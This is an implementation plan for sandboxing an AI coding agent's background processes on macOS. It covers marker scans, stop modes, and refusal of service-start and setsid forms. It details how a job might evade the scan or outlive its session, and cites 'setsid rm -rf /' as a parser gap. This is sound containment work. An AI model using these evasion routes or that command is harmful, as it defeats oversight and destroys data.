# pi-guard boundary step 3 (T24): jobs — Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task by task. Steps use checkbox (`- [ ]`) syntax for tracking. Each task is sized for one fresh implementer subagent: it names its files, the code it starts from, the tests to add and the commands that prove it.

**Goal:** Ship step 3 of the session-boundary redesign on macOS. A command that leaves a process running (`&`, `nohup`, `setsid`, `disown`, a coprocess, a process substitution, or a program that daemonizes itself) runs in the box as a **job**: found by a box-membership scan, listed in `/guard boundary` and `/guard jobs`, checked after every call while it runs, stopped with the session, and named in any later session if pi died first (P3.1). A program that cannot run in the box starts as a **door job** under an allow-all profile with its own control path, after a card every time; setuid and self-sandboxing programs are refused before start; `tart run` follows the owner's probe or stays refused (P3.2).

**Architecture:** The compiled `guard-door` binary (step 2) gains three host-only modes: `--scan` (prototype 1's predicate over every user pid, many markers in one pass), `--stop` (re-check, SIGTERM, grace, re-check, SIGKILL) and `--alive` (pid + start time + unsandboxed). Every boxed run's profile also allows writing one per-session marker `<markers>/.job/probe`, so a session-wide scan finds whatever any run of the session left behind; the run's own marker tells which call started it. `src/box/jobs.ts` holds the job table, the scan/stop wrappers and the job record. `decide()` keeps refusing lifetime forms unless its caller opts in with `jobs: true`, and then only the local, in-box forms stop being refused; the route check refuses any job whose call would not run in the box. `extensions/guard.ts` wires the scan into every boxed call's end, the after-run checks into every `tool_result` while a job runs, the stop and scan into `session_shutdown`, and leftovers into `session_start`, the status line, `/guard jobs` and `/guard stop <id>`. P3.2 adds `src/door/job.ts`: a pure door-job verdict, the allow-all profile, and the start path at the door server.

**Tech Stack:** TypeScript ESM, Bun (`bun test`), node (pi's runtime), C (`door/guard-door.c`, Apple clang), macOS `sandbox-exec` (SBPL), `libproc` / `sandbox_check`, Z3 (`test/z3`), Dafny 4.11 (on oma only), fast-check.

**Spec and sources** (spec files at the worktree root; everything else lives only in the main checkout, so use absolute paths):
- `SPEC-boundary.md`: row `T24`; `§C` give-up 5, Known limits (write gap while a job runs; a process a host service starts is out of reach), Open items "Door job under an allow-all profile" and "`tart run`"; `I.job`, `I.boundary`, `I.door`, `I.keep` (door job: once, never standing), `I.report`; `V34`, `V36`, `V38`, `V39`.
- `SPEC-decidable.md`: `V17`, `V23` (staging: "Until `T24`, on Linux until `T27`, and under `/guard off`: every identifiable lifetime form refused, as at `aeb7e07`"), `I.admit` (`job_run` refused by name), `I.lifetime`, `§C` proof duties and the `serviceKind` decision (start / schedule: "in the box → a job when its process stays in the box, else a wall that is never granted").
- Roadmap: `/Users/noomz/Projects/Opensources/pi-extensions/docs/superpowers/plans/2026-12-17-pi-guard-session-boundary-roadmap.md` lines 54-104 (Rules for every PR) and 314-341 (Step 3).
- Step 2 plan (format, D1-D8, harness, OQ1-26): `/Users/noomz/Projects/Opensources/pi-extensions/docs/superpowers/plans/2026-12-20-pi-guard-boundary-step2.md`; how it ran: `/Users/noomz/Projects/Opensources/pi-extensions/.planning/STATE-step2.md`.
- Evidence: `/Users/noomz/Projects/Opensources/pi-extensions/.planning/research/redesign/P-prototypes.md` (prototype 1: scan of ~900 user pids in 15-21 ms in C; the "is sandboxed" test and a control path are both required; probe files must exist; the marker must be unique per session) and `P2-attribution-doorjob.md` "Prototype 2: a door job" (double-forked daemon found and stopped; each door job needs its own control path; setuid exec and nested `sandbox_apply` fail under the allow-all profile; `tart run` untested).

All code paths below are relative to `pi-guard/` in the worktree `/Users/noomz/Projects/Opensources/pi-extensions-worktrees/t24-step3`. Run every command from `/Users/noomz/Projects/Opensources/pi-extensions-worktrees/t24-step3/pi-guard`. Line numbers were read at `9c73fae` on 2026-12-21; re-check them with `/opt/homebrew/bin/rg -n` before editing. Review G1 (Gemini, end of this file) amended D1, D2, D4, D5, D6, D7, D8, D9, D9b, D10, the file lists of Tasks 2, 4, 5, 6, 7, 11, 12, Open questions 2, 5, 6, 9, and added Open questions 13-17; its per-task amendments are part of each task.

## Overrides of the roadmap

1. **One branch, stacked commits.** Both PRs land as commits on `feat/pi-guard-boundary-step3` in this worktree, base `9c73fae` (`feat/pi-guard-redesign` `5b4454c` + the `T24` status flip). The roadmap's `feat/pi-guard-record` no longer exists. No per-PR worktree, no merge, no push, no install. A "PR" is a group of commits whose last message names it (`T24 P3.x: ...`).
2. **Order.** P3.1 (Tasks 0-8), then P3.2 (Tasks 9-12), then the gate (Task 13). All serial: P3.2 builds on `src/box/jobs.ts`; both edit `extensions/guard.ts`, `src/box/run.ts`, `src/ui.ts`, `door/guard-door.c`.
3. **Base builds.** "Branch point" in every Perf item = `9c73fae`, extracted in Task 0 to `/tmp/pg-base-t24/pi-guard`. The `V17` baseline stays `aeb7e07`.
4. **Outside review instead of owner review.** This plan: Gemini (`agy`). P3.1: Codex. P3.2: Gemini. Recipes: step 1 plan "Outside review"; read-only, file list in an untracked `.review/` deleted before the gate.
5. **Out of scope:** install, push, merge, edits to `SPEC*.md` (status flips are the main thread's), `T13` shadow files, and the live `~/.pi/agent/AGENTS.md` (Task 8 ships its replacement text as a repo file; the owner applies it at install).
6. **Declared intermediate states.** Nothing is installed until the gate. Between P3.1 and P3.2 a `tart run` is refused as at `aeb7e07` (a lifetime form on a host route, or a plain door call killed at the call's end). No commit leaves a call that `aeb7e07` refused or asked now running unasked, except the local lifetime forms in the box (give-up 5).
7. **Open questions live in this file** (end). Tasks follow the provisional answer; an owner overrule changes the named task.

## Design decisions this plan fixes

- **D1 Two markers per run.** Each boxed run's profile allows `file-write-data` on two pre-created literals: the run marker `<markers>/<runId>/probe` (exists today, `src/box/run.ts:305-318`, `src/box/seatbelt.ts:246-248`) and the session marker `<markers>/.job/probe`. `.job` cannot be a run id (`RUN_ID` in `src/door/places.ts` must start with a word char), so no client can name it at the relay. Both allows move out from behind `policy.door` into a new `policy.jobs` (set whenever jobs are on, read-only runs too); the marker root's read deny (`src/box/seatbelt.ts:274`) keys on `policy.jobs?.markerRoot ?? policy.door?.markerRoot`. Review G1 F7: both probe files are created mode `0400`, so the box's write is refused by file mode while `sandbox_check` (the profile only) still reports the literal writable; Task 2 measures this, and if the scan stops flagging under `0400`, the files stay `0600` and the README states the residual (a boxed run can grow the probe on the boot volume) (OQ15). Scan predicate per prototype 1: `sandboxed && writable(marker) && !writable(control)`, control = `<markerRoot>/control` (exists today). The box must not be able to unlink, rename or replace either marker or its folder (`deny file-write*` on the marker root stays; only `file-write-data` on the two literals is allowed); Task 2 proves it under real `sandbox-exec`. (OQ1)
- **D2 Scan in C, host only.** `guard-door --scan <control> <marker>...` walks `proc_listallpids` once, keeps pids of our uid, tests "sandboxed" and the control once per pid and each marker after, and prints one tab-separated line per hit: `<markerIndex> <pid> <ppid> <pgid> <startSec>.<startUsec> <comm>`. `--stop <graceMs> <control> <marker>...` re-checks the predicate for each pid immediately before each `kill` (pid reuse), sends SIGTERM, waits, rescans, SIGKILLs what is left (re-checked), rescans, prints what is still flagged, exits 0 when nothing is. `--alive <pid> <startSec>.<startUsec>` exits 0 only when that pid exists, has that start time (`PROC_PIDTBSDINFO` `pbi_start_tvsec`/`usec`) and is not sandboxed. All three exit 77 when `guard-door` itself is sandboxed: `sandbox_check(getpid(), NULL, 0) != 0` (an error counts as sandboxed). Review G1 F3, fail closed everywhere: `flagged()` is true only for `sandbox_check(sb) == 1 && check(marker) == 0 && check(control) == 1` (an error on the control, `-1`, is never "denied"); the relay's `member()` (`door/guard-door.c:288`, `:294`, same bug since step 2) takes the same rule. Before a scan, the control and every marker must `lstat` as regular, non-link files owned by `getuid()`, else exit 2 and scan nothing. `proc_listallpids` is sized with headroom and retried until the count fits; pids `<= 1`, `getpid()` and other uids are skipped. `comm` is printed base64 (`b64enc`), never raw; TypeScript decodes it and shows it through `printable()`. `--stop` signals one pid at a time with `kill(pid, sig)` (never a group), checks `start_of(pid)` before and after `flagged()` and right before each kill, polls every 50 ms during the grace (returns early when all are gone), then repeats SIGKILL + rescan up to 5 rounds (a respawning parent). `--start <pid>` prints `<sec>.<usec>` of a pid (Review G1 F4.1: node cannot read it; pi-guard records its own start with it). No compiler or a failed build → jobs off for the session (the refusal of `aeb7e07` stays; the view says why).
- **D3 Jobs on.** `jobsReady = backend seatbelt && box configured && box enabled && !paused && doors ready && ctx.hasUI`. Only then does `guard.ts` pass `jobs: true` to `decide()`. No UI keeps the refusal (`V17`: a give-up holds in an interactive session only). (OQ4)
- **D4 Which forms become jobs.** `jobFormWhy(parsed)` in `src/admit.ts`: the forms whose processes stay in the box — background `&` / `sudo -b` / process substitution (`parsed.detached || parsed.hasBackground`), a coprocess, `nohup` (a `PLAIN_WRAPPERS` member, `src/parse.ts:131`, so its inner command is parsed and checked), and `disown` (its arguments are job ids, no command) (set `IN_BOX_STARTS = {disown}`). Review G1 F1: `setsid` and `daemonize` are not wrappers in the parser (`src/parse.ts:131`), so `setsid rm -rf /` is one command named `setsid` and every check would miss the inner command; both stay refused (OQ5), with a `V38` hint naming `X &` or `nohup X &`. Every other `serviceKind` start (`crontab`, `at`, `batch`, `launchctl`, `systemctl`, `systemd-run`, `loginctl`, `brew services`, `git maintenance start`, `tmux`, `screen`, `start-stop-daemon`) hands work to a service outside the box, or to a terminal server: still refused (stage `unsupervised`). A lifetime form in any remote script stays refused, jobs on or not (`V23`). (OQ5)
- **D5 Where the refusal lives.** `analyse()` (`src/decide.ts:392`) refuses as today unless `deps.jobs === true`, the remote part is empty, and every local reason is a job form; then the pipeline goes on as if the form were absent and the decision carries `job: <why>`. `decidePaused` (`:355`), the ssh door's `decide()` (`src/door/builtin.ts:423`), the shadow, `decide-base` and `door-base` pass no `jobs` and refuse as at `aeb7e07`. `bashRoute` (`src/route.ts:76`) gets `job: boolean` in `RouteInput`: a job call whose route would be `legacy` is `block` (net, host-only, outside-root, publish, walled, Linux, paused, box off). The block text is the `aeb7e07` line (`extensions/guard.ts:2314`) plus why it could not run in the box. Review G1 F2: (1) `bashRoute` checks `i.job` first: `!seatbelt || paused || !configured || !enabled || !hasUI || outside !== undefined || walled` → `block`, before the monitor branch (`src/route.ts:79` returns `card` for a monitor denial with `outside`, and that card's yes runs on the host); a job's card yes is `box` or `block`, never a host run. (2) In `gate()` (`extensions/guard.ts:2311-2367`), after the non-monitor denials keep their own text: a `d.job` call is blocked unless `jobsReady(ctx)` holds again right then and the route is `box` or `card`; a `d.job` call whose `boxGate` or `boxRun` did not return `"boxed"` is blocked (`:2331` would show a host card with `boxOnYes` false). (3) `startBox` re-checks jobs-ready and fails the run (`fail(...)`) when a marker cannot be made for a job call (today `src/box/run.ts:313-317` runs on without one). (OQ17)
- **D6 Scan after every boxed call.** In `finishBox` (`src/box/run.ts`), before `run.wrappedRun.cleanup()` (`:652`): one scan with the run marker. Hits = a new job started by this call (any call, lifetime form or not: a self-daemonizing program is a job too, closing the `SPEC-decidable` Known limit on macOS). A run with a job keeps its run marker and its pending walk until the job ends (`cleanup` drops the profile file and the watch, not the marker); the agent's result gets one line naming the job. Review G1 F5.1: `closeWalk` runs inside `afterRun` (`src/box/run.ts:247`), before the scan; it moves out of `afterRun` into `finishBox` after the scan, and runs only when no job was found. The pending walk is written at `startBox` (`recordWalk`, `:235`, `:369`) and carries `owner = { pid, start }` of this pi from then on. Review G1 F5.3: an aborted call (`tool_execution_end`, `extensions/guard.ts:1381`) scans its run marker before `cleanup()` too. Review G1 F5.4: a failed scan logs `jobScan: "failed"`, warns, and keeps the run marker and walk for the next check; session-marker hits are never attributed to this run. A server job can listen: the profile denies only `network-outbound` (`src/box/seatbelt.ts:227-228`), not bind or inbound. Until `T25` the box cannot connect to `localhost`, so the agent's own `curl localhost:8765` takes the `net` route to the host, as at `9c73fae`.
- **D7 After-run checks while a job runs.** At every `tool_result` (any tool) while the table has a live job: one scan of the session marker and every live job's run marker; ended jobs are closed (marker and walk dropped, `job` log entry); each live job's walk (`settleOrStuck` over `walkOf(run)`: link checks and protected-name restore over its roots, added folders included) runs again. Refused writes a job makes after its call are not read from the kernel log this step (OQ8). Review G1 F5.2: a job's walk is a window, not its first run's baseline: after each check its `before` stamps are taken again from disk, and the paths written in the window by an approved `edit` / `write` (their input path) or an exact grant join its `allowExact` for that window, so a later approved edit is never moved aside or restored (OQ13). The walls `checkJobs` returns are appended to the current `tool_result` as one `pi-guard: while job jN ran: …` line and logged on its `box-result` entry as `jobWalls`.
- **D8 Session end.** `session_shutdown` (reason other than `reload`): stop every job (`--stop` over the session marker and every job marker), rescan, run each job's walk once more, append the `jobs-end` log entry (`V39`), then stop the doors. The markers folder and the job record are removed only when the rescan is empty; otherwise they stay for a later session. On `reload` the jobs are left running and the record kept; the next `session_start` of the same session id in the same pi pid adopts them (OQ3). Each door start has its own instance name (`<session8>-<instance>`, `src/door/places.ts`), so adoption finds the old `.jobs` record by its `session` field and owner pid, keeps the old markers folder (the reload's `DoorServer.stop` is called with `keepMarkers`), and claims the record (rewritten with `adoptedBy: <new name>`) so `leftovers()` skips it. At session end the old name's markers folder and record are removed with the new ones. A `session_start` that finds jobs of the previous session of this process still in the table ends them first. Review G1 F5.3: `endJobs` runs whenever the table has a job or job places were made this session, whatever `/guard off`, `/guard box off` or the relay say (OQ14); a relay exit (`extensions/guard.ts:510-516`, `src/door/server.ts:290-296`) stops the doors but keeps the markers while jobs live (`stop({ keepMarkers: true })`), and the scan binary path and job places are held apart from `doorServer`. Review G1 F10.1: on `reload`, the in-memory table is cleared and only the `.jobs` record carries the jobs, so adoption is the same whether pi reloads the module or not; the adopted table's counters start above the largest adopted `jN` / `dN`.
- **D9 Owner and leftovers.** The door owner record `s/<name>.owner` (`src/door/server.ts:280` writes `{ pid, relay }`; `src/door/sweep.ts:77-83` reads `pid`) gains an optional `start` (from `guard-door --start`, Review G1 F4.1); the field stays `pid` (F4.3); the job record `s/<name>.jobs` (JSON) beside it lists the jobs. Both are under `DOOR_HOME`, which no box or file tool writes. "Owner gone" = `guard-door --alive` exits exactly 1 for the recorded pid and start time (pid reuse and a box process cannot pass it); exit 0 is alive; any other exit, a spawn error or a timeout is `unknown`, which is never stopped and never swept (Review G1 F4.2, OQ2). At `session_start`, before `sweepStale` and `finishPendingWalks`: for each other record, scan its markers; owner alive → named, never stopped; owner gone → stopped, its walks finished, then its places swept. `sweepStale` and `DoorServer.stop` never remove a markers folder whose job record still lists processes; `finishPendingWalks` skips walks owned by a live owner. (OQ2) Review G1 F4.4: `stop({ keepMarkers: true })` also keeps `s/<name>.owner` and `s/<name>.jobs`; `sweepStale` reads names from `/\.(sock|owner|jobs)$/` (today `:71` reads only sock and owner), follows `adoptedBy`, keeps any place whose owner or adopter is not `gone` or whose markers still scan hits, and removes `<name>.jobs` and `j/<name>/` with the rest. Review G1 F4.5: `DoorServer.start` no longer sweeps on its own (`src/door/server.ts:252`); `session_start` runs, once `buildDoor` resolves and before the walks: adopt or `endJobs("switch")` → `leftovers()` → `sweepStale` (with the `keep` hook) → `finishPendingWalks`; `finishWalks` (`extensions/guard.ts:1238`) waits for that chain instead of running beside `startDoors`. With no binary, leftovers and the sweep's job rule are skipped and every place with a `.jobs` record is kept.
- **D9b Commands.** `/guard jobs` lists this session's jobs and door jobs (id, command first line, pids with names, start time) and leftovers (owner pid, alive or gone). `/guard stop <id>` stops one job of this session or a leftover of a gone owner; a leftover of a live session is refused with its owner's pid. Ids: `j1`, `j2`… for box jobs, `d1`… for door jobs, per session; a leftover is `<name>:jN` (Review G1 F10.3), and `/guard stop` takes it only when the automatic stop of a gone owner left processes behind. (OQ6, OQ7)
- **D10 Door job (P3.2).** Trigger: `guard-door --job <program> <args>` from the box (OQ9); on the wire the client sends `!job <run> <b64 argv>...`, which the relay parses into `"job":true` from its own boolean (`!` fails `run_ok`, so an old relay refuses it) (Review G1 F6.5); `DoorServer.handle` branches on `job` before the built-in dispatch (`src/door/server.ts:420`). Checks: the call must be a plain door call (`door.plain && door.member`; a helper such as `pgrep` or a built-in program is refused as a door job, F6.1); every plain-door check of `doorVerdict` (step 2 D6); a door-job refusal key `crossingKey({ kind: "door-job", ... })` refused for the session after No (`V33`); plus the real path's setuid or setgid bit, `sandbox-exec` by real path, and the `com.apple.security.app-sandbox` entitlement (`/usr/bin/codesign -d --entitlements - --xml <real>`, clean env; Review G1 F6.4, measured on this Mac 2026-12-21: `/bin/echo` exits 0 with empty stdout, an unsigned file exits 1 with "code object is not signed at all". Rules: exit 0 and empty stdout → none; exit 0 and a plist → sandboxed only when the key `com.apple.security.app-sandbox` is followed by `<true/>`; exit 1 with that unsigned message → none; anything else → `unknown` → refused) (OQ16). `tartRun`: the folded basename of the real path or of argv0 is `tart` and the first non-option argument is `run` or not a known read-only verb (`list`, `ip`, `get`, `--version`) (F6.3). Card every time: no session answer, never offered by `/guard keep`, a secret-marked session asks the same. Facts bound at the card (real path, dev, ino, size, mtime, mode, sha256, entitlements) are re-checked right before spawn (`V40`), together with a fresh `doorFacts` on a fresh ctx, `workDirWhy`, `live.hasUI` and `jobsReady`, as the plain door's choke point does (`src/door/server.ts:411-445`) (F6.2). The spawn awaits `spawn` or `error` before the job is recorded and the client answered. The exit-71 check reads the log only when it `lstat`s as a regular file, at most 64 KiB (F6.6); the notice waits in `pendingJobNotices` until the next `tool_result` appends it (F10.2). A door job is never pushed to `box.doorOnce` (`extensions/guard.ts:573`), so `/guard keep` never lists it (F6.6). Profile: `(version 1) (allow default) (deny file-write* (subpath <markerRoot>) (with message "PG-<doorJobId>")) (allow file-write-data (literal <own marker>))`, with its own control `<markers>/.dj-<n>/control` inside the denied subpath; its own marker and control in `<markers>/.dj-<n>/`, which session boxes cannot write. Review G1 (beyond F3.1): denying the whole marker root keeps a door job from deleting the session control (which, with the step 2 relay's `== 0` control test, would let it pass `member()` for an in-flight run id it can list) and from removing its own marker; this replaces the stated residual. Scans and stops are grouped by control: each door job is scanned with its own control, never `<markerRoot>/control` (F6.6). Spawned detached, stdin `/dev/null`, output to `DOOR_HOME/j/<name>/<id>.log` (the box can read it), env and cwd as a plain door (step 2 D8). Exempt from the call-end kill of door processes (`src/door/server.ts:100-114`). Exit 71 within 1 s with `sandbox_apply` in its log → reported "cannot run under the allow-all profile; refused as a job". Residual, stated: an allow-all job can remove its own marker and vanish from the scan.

## Global Constraints

- macOS only. Every change is gated on `jobsReady` (D3). Each task that changes routing or deciding adds a test with a bwrap-named backend, one with `/guard off`, and one with no UI, each showing the `aeb7e07` refusal of `cmd &` unchanged (`stage: "unsupervised"`, same reason text).
- `V23` staging: lifetime forms stop being refused only on macOS, guard on, in the box. A remote script's lifetime form (plain `ssh`, the ssh door, a machine in the task) is refused as at `aeb7e07`. `job_run` stays refused by name (`src/admit.ts` `admitTool`).
- `V17`: each removed refusal names give-up 5 of `SPEC-boundary.md` `§C` in its commit message and in the PR's `V17` table. `BASE_ALL=1 bun test test/decide-base.test.ts` stays `MOVED = {}` (jobs off); the jobs-on differential (Task 4) names every move as give-up 5 by predicate, not by list.
- Standing answers: none written, none read. A door job is never standing (`I.keep`).
- New state (owner start time, `.jobs` record, `.job` and `.dj-<n>` folders, new log entries) is additive: `aeb7e07` and `9c73fae` load with it present and ignore it (test with `test/fixtures/old-build-load.ts`).
- Verification of each task: `bunx tsc --noEmit` exits 0 and the task's `bun test <files>` exits 0. Last task of each PR: `bunx tsc --noEmit && bun test test && BASE_ALL=1 bun test test/decide-base.test.ts`.
- Unit rule: a behaviour change extends `test/props.test.ts`, `test/z3.test.ts`, `proofs/Decide.dfy` for its ids, with `test/z3/encode.ts`, `src/rules-z3.md` and `test/dafny/model.ts` in the same commit when they model it. Any `.dfy` edit: run the oma recipe (step 1 plan Task 0 step 4, `/tmp/pg-dafny.sh`; rsync to `omarchy-ts:.cache/pi-guard-verify/pi-guard/`, `ssh omarchy-ts bash -l .cache/pg-dafny.sh`, `scp` `model.cjs` back) before `bun test`, and update `proofs/README.md` counts. Decide is 66 lemmas at `9c73fae`.
- Tests that need real `sandbox-exec` or the compiler skip with a printed reason off darwin or without a compiler; on this Mac they run and the gate counts them. Every test that starts a process stops it by pid in `afterEach`.
- Stage files by explicit path. Use `/opt/homebrew/bin/rg` and `/opt/homebrew/bin/git` (`git`, `ls`, `rg` on PATH are wrappers). No `timeout` command.
- Commit messages: `T24 P3.x: <subject> (<ids>)`, ending with `Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>`.

## Review Focus

1. **A job outlives the session that owns it.** pi exits by `/quit`, Ctrl-C twice, SIGHUP (terminal closed), `kill -9`, reload, `/new`, resume. Expect: stopped at every graceful end except reload (adopted); after `kill -9`, named and then stopped by the next session (Task 6 tests 3-6).
2. **The scan misses a job.** The job double-forks, calls `setsid`, execs a setuid helper, or deletes files in the marker folder. Expect: found while in the box; the marker cannot be removed from the box (Task 2 test 3); a setuid exec fails in the box anyway.
3. **The scan flags the wrong process.** Another live pi session's job, a door job, an unsandboxed process, or a system daemon with a broad sandbox. Expect: none flagged; another live session's job named, never stopped (Task 1 test 2, Task 6 test 5).
4. **A job writes into the session's folders between calls.** It writes a protected name, plants a link out of a root, or fills an added folder. Expect: the after-run checks at the next `tool_result` catch it like a run's own writes (Task 5 test 4).
5. **Output of a job.** A job that writes to the bash tool's pipe after the call returned. Expect: no hang of the next call; the boundary prompt and AGENTS.md text say to redirect output to a file (Task 5 test 6, live check).

---

## Live harness (every PR)

As step 2: scratch clone `git clone /Users/noomz/Projects/Opensources/tunnelkeeper /tmp/pg-live/tunnelkeeper`, then in a herdr pane `pi -ne -e /Users/noomz/Projects/Opensources/pi-extensions-worktrees/t24-step3/pi-guard`, the `pg` jq helper from the roadmap. A run that may write `~/.pi/agent/pi-guard.json` or `standing.json` copies it first and restores it after. Scenarios marked **owner-run** need the `mac_jr` VM; the implementer records "owner-run, not run" and runs the fallback.

**Unit-level fallback** when pi cannot run: `bench/job-harness.ts` (Task 5) runs the real profile, `sandbox-exec`, the compiled `guard-door` and the `JobTable` with a scripted session (start, calls, shutdown, crash) and prints one line per scenario. It runs in every PR anyway.

---

### Task 0: Baseline and base measurements

**Files:** create `bench/job-scan.ts` (base shape only), `bench/RESULTS.md` section "Step 3 base (9c73fae)". Nothing in `src/`.

- [ ] **Step 1: Check the worktree.** `/opt/homebrew/bin/git log -1 --format=%h` is `9c73fae`; `git status --short` clean; `node_modules` and `test/dafny/build/model.cjs` present; `xcode-select -p` exits 0.
- [ ] **Step 2: Base builds.** As step 2 Task 0 step 2: `9c73fae` → `/tmp/pg-base-t24/pi-guard`, `aeb7e07` → `/tmp/pg-base-t24-aeb/pi-guard`, `node_modules` symlinked.
- [ ] **Step 3: Test and Dafny baseline.** `bunx tsc --noEmit && bun test test 2>&1 | tail -5` exits 0 (step 2 gate: 3792 pass / 33 skip / 0 fail); Dafny on oma: Glob 13, Rules 19, Decide 66, 0 errors.
- [ ] **Step 4: Base numbers.** `bun bench/latency.ts` p50; boxed `true` per-call median from `bun bench/door-rtt.ts` (its "boxed true" line), 20 runs; user pid count (`ps -U $(id -u) | wc -l`). Write them under "Step 3 base (9c73fae)".
- [ ] **Step 5: Session-switch facts.** From `node_modules/@earendil-works/pi-coding-agent/dist` (`/opt/homebrew/bin/rg -n 'session_shutdown'`), record which of `/new`, resume, fork, reload, SIGHUP, Ctrl-C emit `session_shutdown` and with which `reason` (reload is `"reload"`, `agent-session.js:3103`). Write the table into this plan's OQ3 answer line in the same commit.
- [ ] **Step 6: Commit** `T24 P3.1: bench base for step 3 (latency, boxed call, pid count)` with the numbers in the body.

---

## P3.1 Jobs in the box

Lands `I.job` (box jobs), `V23` (T24 stage), `V34` (a job runs only in the box), `V36` (jobs in the view and prompt), `V39` (job log entries). Removes the refusal of local lifetime forms in the box (give-up 5). `job_run` stays refused.

Review focus (Codex): Review Focus 1-5 above; the jobs-on gate (D3) on every path; remote and service-start forms still refused; no marker removable from the box; `--stop` re-checks before each kill; Linux unchanged.

### Task 1: Scan, stop and alive modes in `guard-door`; job places

**Files:** modify `door/guard-door.c` (`main` at `:629`; reuse the predicate at `:292-294`), `src/door/places.ts`; tests `test/door-build.test.ts`, new `test/box-jobs.test.ts`.

**Interfaces:**
- Produces (`src/door/places.ts`): `JOB_DIR = ".job"`; `jobMarkerOf(p: Pick<DoorPlaces, "markers">): string` → `<markers>/.job/probe`; `controlOf(p: Pick<DoorPlaces, "markers">): string` → `<markerRoot>/control` (the existing `control`); `doorJobDir(p, n: number): string` → `<markers>/.dj-<n>` (used in Task 10); `jobRecordOf(p: Pick<DoorPlaces, "socket">): string` → `s/<name>.jobs`; `jobLogOf(p: DoorPlaces, id: string): string` → `<home>/j/<name>/<id>.log`.
- Produces (C): the three modes of D2, exit codes 0 (ok / nothing left / alive), 3 (left), 1 (not alive), 2 (usage), 77 (caller sandboxed).

- [ ] **Step 1: Failing tests** (real binary, darwin with a compiler; each spawned process killed by pid in `afterEach`):
  1. `test/box-jobs.test.ts` "scan finds a double-forked daemon": profile `(allow default)(deny file-write*)(allow file-write-data (literal M))` with `M` pre-created; under it run a fixture `test/fixtures/jobs/daemon.sh` (`( setsid sh -c 'sleep 60' & ) ; exit 0`); `--scan <control> M` prints exactly one line whose pid's `ppid` is 1 and `comm` is `sleep`.
  2. "scan never flags an unsandboxed process, a box of another marker, or a profile that allows the control": three sleepers (plain; profile with marker `M2`; `(allow default)` only); `--scan <control> M` prints nothing for them.
  3. "one pass, many markers": two boxes with markers `A`, `B`; `--scan <control> A B` prints index 0 for A's pid and 1 for B's.
  4. "stop re-checks and ends the job": `--stop 500 <control> M` exits 0 and a rescan is empty; an unboxed sleeper started beside it is still alive afterwards; `test/door-build.test.ts` checks that the C kill loop calls `flagged(` for each pid right before `kill(` (pid reuse).
  5. "alive": `--alive <process.pid> <its start>` exits 0; a wrong start time exits 1; a dead pid exits 1; run inside a box, every mode exits 77.
  6. `test/door-build.test.ts`: `jobMarkerOf` is under `markers`, its folder name fails `RUN_ID`; `doorJobDir(p, 1)` fails `RUN_ID`; `jobRecordOf` and `jobLogOf` are under `DOOR_HOME` (never written, `containsNever` true).
- [ ] **Step 2: Run** `bun test test/box-jobs.test.ts test/door-build.test.ts`. Expected: FAIL (unknown mode / missing exports).
- [ ] **Step 3: Implement** the C modes (one `flagged(pid, marker, control)` used by scan, stop and the relay; start time from `proc_pidinfo(PROC_PIDTBSDINFO)`) and the `places.ts` exports. The build hash changes with the source, so the content-addressed folder is new (no stale binary).
- [ ] **Step 4: Run** the same tests. Expected: PASS. Then `bunx tsc --noEmit`.
- [ ] **Step 5: Commit** `T24 P3.1: guard-door scan, stop and alive modes; job places (I.job)`.

### Task 2: Every boxed run carries the session marker

**Files:** modify `src/box/types.ts` (`BoxPolicy` at `:17`: `jobs?: { marker: string; session: string; markerRoot: string }`; Review G1 F8.1), `src/box/seatbelt.ts` (`:246-248`, `:273-274`), `src/box/run.ts` (`:305-321`); tests `test/box-seatbelt.test.ts`, `test/box-jobs.test.ts`.

**Interfaces:**
- Consumes: `jobMarkerOf`, `markerOf` (Task 1, step 2).
- Produces: `startBox` creates `<markers>/.job/probe` once per session (mode 0600, folder 0700) and the run marker for every run when `deps.jobs?.()` returns places, independent of `deps.door`; `BoxDeps.jobs?: () => { places: Pick<DoorPlaces, "markers"> } | undefined`.

- [ ] **Step 1: Failing tests:**
  1. `test/box-seatbelt.test.ts` "jobs on: the profile allows file-write-data on both markers and nothing else under the marker root": the deny on `(subpath markerRoot)` precedes both literal allows; the read deny stays; a read-only run (no roots) carries them too.
  2. "jobs off: no marker lines" (profile byte-identical to `9c73fae` for the same policy).
  3. Real `sandbox-exec`: from inside the box, `rm`, `mv`, `ln -sf` on `.job/probe` and `rm -rf`/`mv` of `.job/` all fail, and so does creating a new file beside it; `printf x >> probe` and `: > probe` (write-data; the content does not matter to the predicate) succeed; `--scan` with the session marker then still flags the box's sleeper.
  4. Two runs of one session: a sleeper left by run A is flagged by the session marker after run A's marker is gone.
- [ ] **Step 2: Run** `bun test test/box-seatbelt.test.ts test/box-jobs.test.ts`. Expected: FAIL.
- [ ] **Step 3: Implement.** `seatbeltProfile` writes the two literal allows when `policy.jobs` is set (with or without `policy.door`, one deny on the marker root either way); `startBox` fills `policy.jobs`.
- [ ] **Step 4: Run** the tests. Expected: PASS.
- [ ] **Step 5: Commit** `T24 P3.1: every boxed run carries the session job marker (I.job, D1)`.

### Task 3: Lifetime split, the jobs opt-in, and the route check

**Files:** modify `src/admit.ts` (`outlivesWhy` `:262`, `lifetimeWhy` `:284`), `src/request.ts` (`:28-69`), `src/decide.ts` (`DecideDeps` `:64`, `Decision`, `unsupervised` `:262`, `analyse` `:392`), `src/route.ts` (`RouteInput`, `bashRoute` `:76`); tests `test/admit.test.ts`, `test/route.test.ts`, `test/gate.test.ts`, `test/remote.test.ts`.

**Interfaces:**
- Produces (`src/admit.ts`): `IN_BOX_STARTS: ReadonlySet<string>` = `setsid`, `disown`, `daemonize`; `jobFormWhy(parsed: ParseResult): string | undefined` (the `outlivesWhy` text when every reason in the parse is a job form, D4; else undefined); `remoteLifetimeWhy(prep: Prep): string | undefined` (`on <host>: ...`). `lifetimeWhy` and `outlivesWhy` keep their text and meaning.
- Produces (`src/decide.ts`): `DecideDeps.jobs?: true`; `Decision.job?: string`. `analyse`: when `lifetimeWhy(prep)` is set, refuse as today unless `deps.jobs === true && !remoteLifetimeWhy(prep) && jobFormWhy(prep.parsed)`; then continue with the rest of the pipeline and set `job` on whatever decision it returns.
- Produces (`src/route.ts`): `RouteInput.job: boolean`; `bashRoute` returns `"block"` where it would return `"legacy"` for a job.

- [ ] **Step 1: Failing tests:**
